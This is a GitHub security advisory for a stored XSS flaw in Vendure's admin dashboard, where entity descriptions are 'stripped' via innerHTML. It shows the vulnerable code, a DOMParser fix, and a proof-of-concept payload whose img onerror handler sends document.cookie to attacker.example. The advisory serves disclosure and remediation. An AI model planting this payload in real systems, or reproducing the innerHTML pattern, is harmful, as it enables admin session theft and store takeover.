---
id: "ghsa-xhq9-whgq-49j5"
title: "GHSA-xhq9-whgq-49j5: Vendure has stored XSS in the Admin Dashboard via unsafe HTML-stripping (innerHTML) of entity descriptions"
aliases:
  - "GHSA-xhq9-whgq-49j5"
  - "CVE-2026-63459"
order: 79739082
ghsa:
  id: "GHSA-xhq9-whgq-49j5"
  severity: "HIGH"
  published: "2026-09-17T14:49:34Z"
  modified: "2026-09-17T14:49:35Z"
  ecosystems:
    - "npm"
  packages:
    - "@vendure/dashboard"
  cwes:
    - "CWE-79"
---

# GHSA-xhq9-whgq-49j5: Vendure has stored XSS in the Admin Dashboard via unsafe HTML-stripping (innerHTML) of entity descriptions

| Field | Value |
| --- | --- |
| Advisory | GHSA-xhq9-whgq-49j5 |
| Aliases | CVE-2026-63459 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:H/A:N` |
| Weaknesses | [CWE-79](https://cwe.mitre.org/data/definitions/79.html) |
| Published | 2026-09-17T14:49:34Z |
| Modified | 2026-09-17T14:49:35Z |
| Reviewed by GitHub | 2026-09-17T14:49:34Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | @vendure/dashboard | introduced 0, fixed 3.6.5 |  |

## Details

### Stored XSS in the Admin Dashboard via unsafe HTML-stripping (`innerHTML`) of entity descriptions

**Package:** @vendure/dashboard (vendure-ecommerce/vendure, latest master) · 

#### Summary
The dashboard's `RichTextDescriptionCell` "strips HTML" from an entity's `description` by assigning it to a live element's `innerHTML` and reading back `textContent`. This pattern still **executes** active markup: a `description` containing `<img src=x onerror=…>` runs script when the element is parsed (image resource loads even on a detached node in Chromium/Firefox, firing `onerror`). Because `description` is an admin-settable field shown in multiple list views, a lower-privilege administrator can store a payload that executes in a **higher-privilege administrator's** browser when they open the corresponding list — stored XSS leading to admin-session compromise.

#### Vulnerable code
`packages/dashboard/src/lib/components/shared/table-cell/order-table-cell-components.tsx`
```tsx
export const RichTextDescriptionCell: DataTableCellComponent<{ description: string }> = ({ cell }) => {
    const value = cell.getValue();
    const textContent = useMemo(() => {
        if (!value) return '';
        const div = document.createElement('div');
        div.innerHTML = value;          // line 51 — parses/loads active markup; <img onerror> fires here
        return div.textContent ?? '';   // line 52 — reading textContent does NOT undo the side effect
    }, [value]);
    ...
}
```
`innerHTML` does not run `<script>`, but it **does** trigger resource loads / event handlers such as `<img src=x onerror=...>`, `<image>`, `<svg>` handlers — even on a detached element — so the assignment itself is the sink. Reading `textContent` afterwards is irrelevant; the handler has already executed.

#### Reachable from (all use this cell for the `description` column)
- `_products/products.tsx:53`, `_collections/collections.tsx`, `_promotions/promotions.tsx:62`, `_payment-methods/payment-methods.tsx:57`, `_shipping-methods/shipping-methods.tsx:39`.

All of these are `description` fields editable by administrators with the corresponding catalog/promotion/settings write permissions — which, in Vendure's multi-channel model, includes **channel-scoped admins**.

#### Proof of concept
1. As an administrator with `UpdateCatalog`/`UpdateProduct` (e.g. a channel-scoped admin), set a Product's `description` to:
   `<img src=x onerror="fetch('https://attacker.example/'+encodeURIComponent(document.cookie))">`
2. Any administrator who opens the **Products** list in the dashboard renders `RichTextDescriptionCell` for that row → `div.innerHTML = description` → the `onerror` executes in their session.
3. Payload runs with the viewing admin's privileges (e.g. a superadmin) → session/token exfiltration or admin actions → **cross-privilege / cross-channel admin takeover** (chains directly with the channel-scoping IDOR class already reported).

#### Impact
Stored XSS executing in administrators' browsers, escalating a low-privilege (e.g. single-channel) admin to actions as any admin who views the affected list. Account/store takeover.

#### Suggested fix
Strip HTML with an **inert** parser (no script/resource execution) instead of a live element, or sanitize before display:
```ts
// inert: DOMParser documents do not execute scripts or load resources
const textContent = new DOMParser().parseFromString(value ?? '', 'text/html').body.textContent ?? '';
```
(Or render with a vetted sanitizer such as DOMPurify if rich text must be shown.) Audit the codebase for other `element.innerHTML = <untrusted>` assignments used for "stripping".

## References

- WEB: <https://github.com/vendurehq/vendure/security/advisories/GHSA-xhq9-whgq-49j5>
- WEB: <https://github.com/vendurehq/vendure/commit/d7aa42a3f0cb524297a1a2fdf700e4aba9aca684>
- PACKAGE: <https://github.com/vendurehq/vendure>
- WEB: <https://github.com/vendurehq/vendure/releases/tag/v3.6.5>
